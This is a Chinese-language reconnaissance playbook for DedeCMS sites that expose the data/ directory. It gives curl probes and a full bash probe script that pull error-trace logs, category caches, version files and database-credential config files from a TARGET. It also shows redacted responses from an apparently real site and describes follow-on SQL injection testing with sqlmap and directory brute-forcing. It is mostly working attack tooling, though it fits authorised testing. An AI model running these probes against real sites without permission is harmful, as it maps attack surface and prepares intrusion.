# DedeCMS /data 目录非预期信息泄露 —— 探针 + 判据

目标：DedeCMS（DedeCms）把 data/ 目录放在 web 根下的部署（V5.7 SP1 / 20140305 及同代版本）
收益：
  - /data/mysql_error_trace.inc       → 历史全站请求 URI 与参数（后续注入/未授权测试的接口清单）
  - /data/cache/inc_catalog_base.inc   → 全站栏目树（$cfg_Cs，栏目 id / typedir / 名称 / 父子关系）
  - /data/admin/ver.txt                → 精确 build 日期（版本指纹）
定位：信息泄露 / 侦察铺垫，本身不给 shell。

## 0) 根因（先理解，再判断是否值得打）

DedeCMS 官方/运维加固文档里最常抄的一条是
    location ~* ^/data/.*\.php$ { deny all; }
它只覆盖 **.php**。data/ 目录下大量缓存/日志实际是 **.inc** 后缀（或 .inc.php，视版本），
因此这些文件被 nginx 当静态资源直接 serve，形成"目录 403、单个 .inc 200"的组合。

推论（也是最重要的判据）：
  /data/common.inc.php → 403  与  /data/cache/inc_catalog_base.inc → 200
  **在同一份配置下完全正常**，前者不是后者的反证，反而是"只拦 .php"的对照证据。

## 1) 两条核心 GET（无需任何头部/凭据）

curl -sS -k -m 20 "https://TARGET/data/mysql_error_trace.inc" -o trace.inc
curl -sS -k -m 20 "https://TARGET/data/cache/inc_catalog_base.inc" -o catalog.inc

命中判据（互相独立，任一成立即证明 .inc 未被拦）：

A. trace.inc
   HTTP 200；Content-Type 常见 application/octet-stream；
   body 以 `<?php exit();` 或 `<?php  exit();` 开头，每条记录形如：
       Page: /plus/count.php?view=yes&aid=21285&mid=19
       Error: DedeCms错误警告：<font color='red'>连接数据库失败，可能数据库密码不对或数据库服务器出错！</font>
       Time2023-12-01 09:47:08
   注意：首行 exit() 只防执行不防读取，下载后直接当文本 grep，别指望浏览器渲染。

B. catalog.inc（栏目结构缓存）
   HTTP 200；body 以 `<?phpglobal $cfg_Cs;$cfg_Cs=array();$cfg_Cs[` 一类开头（注意文件中 <?php 与下一
   个 token 之间可能没有换行，肉眼像 `<?phpglobal`）；
   内容是可读的 PHP 数组字面量，形如
       $cfg_Cs[1] = array( 'typedir' => '/cn/', 'typename' => '...', ... );
   这是 DedeCMS 栏目分类缓存，**不是**目录占位 "dir"，字节数通常在几 KB ~ 数百 KB。

C. 附加指纹（有则更好）
   curl -sS -k -m 20 "https://TARGET/data/admin/ver.txt"        # 期望 8 位日期，如 20140305 = V5.7 SP1
   curl -sS -k -m 20 "https://TARGET/data/admin/allowurl.txt"   # 默认安装残留：www.dedecms.com / www.desdev.cn / bbs.dedecms.com

## 2) 一键探针脚本

#!/usr/bin/env bash
# usage: bash dedecms_data_dir_recon.sh https://TARGET
T="${1:?usage: $0 https://TARGET}"; T="${T%/}"
UA='Mozilla/5.0'
hit=0

get() { curl -sS -k -m 20 -A "$UA" -o "$2" -w '%{http_code} %{size_download}' "$T$1"; }

echo "== [1] mysql_error_trace.inc"
r=$(get /data/mysql_error_trace.inc trace.inc)
echo "  $r"
if [ "${r%% *}" = "200" ] && grep -q '^Page: ' trace.inc; then
  echo "  HIT records=$(grep -c '^Page: ' trace.inc) bytes=$(wc -c < trace.inc)"
  grep '^Page: ' trace.inc | sed 's/^Page: //' | sort -u > exposed_uris.txt
  echo "  unique URIs -> exposed_uris.txt ($(wc -l < exposed_uris.txt))"
  hit=1
fi

echo "== [2] /data/cache/inc_catalog_base.inc (栏目结构缓存)"
r=$(get /data/cache/inc_catalog_base.inc catalog.inc)
echo "  $r"
if [ "${r%% *}" = "200" ] && head -c 200 catalog.inc | grep -q 'cfg_Cs'; then
  echo "  HIT catalog bytes=$(wc -c < catalog.inc) columns=$(grep -c 'cfg_Cs\[' catalog.inc)"
  # 抽栏目 id 与 typedir/typename（格式随版本略有差异，宽松提取即可）
  grep -oE "cfg_Cs\[[0-9]+\]|'typedir' *= *'[^']*'|'typename' *= *'[^']*'" catalog.inc | head -n 50
  hit=1
fi

echo "== [3] /data/admin/ver.txt"
get /data/admin/ver.txt ver.txt; echo; head -c 40 ver.txt; echo

echo "== [4] /data/admin/allowurl.txt"
get /data/admin/allowurl.txt allowurl.txt; echo; head -c 80 allowurl.txt; echo

echo "== [5] 高危对照项（读不到属正常，读到=直接拿库凭据）"
for f in /data/config.cache.inc.php /data/common.inc.php /data/backupdata/; do
  printf '  %-34s ' "$f"; curl -sS -k -m 15 -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "$T$f"
done

echo "== [6] 目录占位判据（200+3B 'dir' = 存在但不可列举，不是漏洞，也不能据此说文件读不到）"
for d in /data/ /data/cache/ /data/textdata/ /data/tplcache/ /data/admin/ /data/sessions/; do
  b=$(mktemp); printf '  %-20s ' "$d"
  curl -sS -k -m 15 -A "$UA" -o "$b" -w '%{http_code} %{size_download} ' "$T$d"; head -c 20 "$b"; echo; rm -f "$b"
done

[ "$hit" = 1 ] && echo "[+] DedeCMS data/ .inc 非预期读取成立" || echo "[-] 未命中：见正文失败原因"

## 3) 真实回显样本（脱敏，仅证明形态）

GET /data/mysql_error_trace.inc          → 200 / 103314 B
    <?php  exit();
    /*
    Page: /plus/count.php?view=yes&aid=21285&mid=19
    Error: DedeCms错误警告：<font color='red'>连接数据库失败，可能数据库密码不对或数据库服务器出错！</font>
    Time2023-12-01 09:47:08
    */
    共 419 条记录，2023-12-01 ~ 2025-06-19；
    按路径聚合：/plus/count.php 356 条、/plus/star_ajax.php 62 条、/plus/arcmulti.php 1 条。

GET /data/cache/inc_catalog_base.inc     → 200 / 34681 B
    <?phpglobal $cfg_Cs;$cfg_Cs=array();$cfg_Cs[
    （其后为 $cfg_Cs[N] = array('typedir'=>'/cn/', 'typename'=>'...', ...) 的栏目树）

GET /data/admin/ver.txt                  → 200 / 8 B      "20140305"（= V5.7 SP1）
GET /data/admin/allowurl.txt             → 200 / 47 B     "www.dedecms.com / www.desdev.cn / bbs.dedecms.com"
GET /data/                               → 403 / 146 B    403 拦截页
GET /data/cache/                         → 200 / 3 B      "dir"（占位，不可列举）
GET /data/common.inc.php                 → 403 / 548 B    （.php 被拦；注意 403 的 Content-Length 随
                                                            前端/CDN 不同，146B / 548B 都见过）
GET /data/cache/index.html               → 404             证明不是整目录白名单放行

## 4) 拿到清单之后怎么用

A. 从 trace 抽接口 → 打注入/未授权
   grep '^Page: ' trace.inc | sed 's/^Page: //' | sort -u > exposed_uris.txt
   # 典型 DedeCMS /plus/* 前端接口：
   #   /plus/count.php?view=yes&aid=<id>&mid=<id>       回显 document.write('<点击数>')
   #   /plus/star_ajax.php?id=<aid>                     回显评分 JSON
   #   /plus/arcmulti.php?mtype=0&pnum=<n>&tagid=<tag>&callback=<jsonp>
   对每个参数做单参数矩阵（1 / 0 / 999 / 1' / 1 AND 1=1），有变化再上 sqlmap。

B. 从 catalog 抽栏目树 → 扩大攻击面
   # $cfg_Cs 里每个栏目的 typedir 就是前端可访问目录（如 /cn/、/en/、/about/）
   # 用途：
   #   1) 找没出现在导航里的隐藏栏目（栏目 id 跳跃 / typedir 不在首页链接中）
   #   2) 直接拼栏目列表页与详情页 URL，作为 SQLi / 参数测试 / 目录爆破的种子目录
   #   3) 确认是否为 DedeCMS 默认栏目结构（辅助指纹）
   # 例：grep -oE "'typedir' *= *'[^']*'" catalog.inc | sort -u

C. 对候选缓存文件名做小范围枚举（**候选，需逐个实测，不要当成已知存在**）
   /data/cache/inc_catalog_base.inc
   /data/cache/inc_archives_view.inc
   /data/cache/inc_archives_friends.inc
   /data/cache/inc_userlogin.inc
   /data/textdata/textdata.inc
   判据同 B：200 且 head 含 `<?php` + 变量名，且大小不是 3 字节。

## 5) 失败时的常见原因（按概率排）

1) 加固覆盖了 .inc：nginx/宝塔写了 `location ~* ^/data/.*\.(php|inc)$ { deny all; }` → 403。
   这是唯一能整条判死的配置；此时 trace/ver/catalog 全不可读。
2) 该站 MySQL 从未连接失败过 → trace 0 字节或 404；但 catalog.inc / ver.txt 通常仍在，先拿版本与栏目。
3) 缓存被清理/轮转 → 404，或 catalog 很小（刚重建）。价值下降但仍确认 data/ 暴露面。
4) 非默认部署：data/ 移出 web 根，或整站纯静态 CDN（.inc 不在回源缓存里）→ 全部 404。
5) 目标不是 DedeCMS → 先用 /data/admin/ver.txt 的 8 位日期格式与 /data/cache/inc_catalog_base.inc 的
   `$cfg_Cs` 结构判产品，别硬套。
6) CDN 缓存了 403/404 → 加随机 query（?x=rand）重试一次再下结论。

## 6) 注意 / 误报排除

- /data/cache/ 等子目录返回 200 + 3 字节 "dir" 是防护层占位，**不是目录遍历**，也不要据此判定
  "里面文件读不到" —— 必须对具体文件名单独发请求。
- 只有 body 里真的出现 `<?php` + `Page:`（trace）或 `$cfg_Cs`（catalog）才算读到真实文件。
- /data/common.inc.php 或 /data/config.cache.inc.php 可读时属于更高级别（内含数据库账号口令），
  需立即升级处置；本环境两者均 403，别把它们当已通。
- 这类泄露的严重度不要虚高：单独看是 low（目录结构/历史 URI），只有在后续据此打通 SQLi 或未授权
  接口时才升到 medium/high。记录时把"机制"和"已确认影响"写清，别把栏目树说成数据库导出。
